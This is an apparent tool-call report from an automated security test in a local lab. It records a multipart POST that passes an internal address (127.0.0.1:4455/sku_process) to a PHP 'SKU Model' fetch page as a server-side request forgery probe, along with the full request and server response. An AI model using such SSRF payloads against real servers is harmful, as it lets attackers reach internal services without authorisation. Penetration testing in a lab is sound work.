# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-10
- **Identifier**: ssrf_sku_process_upload_test
- **Call ID**: 3EOzUjP32JZn2JJyhYATZndMM5i

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: |-
    ------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name="url"

    http://127.0.0.1:4455/sku_process
    ------WebKitFormBoundary7MA4YWxkTrZu0gW--
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (361 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 159

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="url"

http://127.0.0.1:4455/sku_process
------WebKitFormBoundary7MA4YWxkTrZu0gW--
[info] remote 127.0.0.1:8081 is open
[info] dns: 234ns, connect: 156.306µs, server: 24.695445ms, total: 25.248643ms
[info] response: HTTP/1.1 200 OK (body size: 453)
[info] request packet [size:361] saved to /home/djx/yakit-projects/temp/http-request-1125844649.txt
[info] response packet [size:651] saved to /home/djx/yakit-projects/temp/http-response-398707064.txt
[info] response packet (651 bytes):
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 14:20:21 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 453

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
    

</body>
</html>

``````````

## STDERR

(empty)
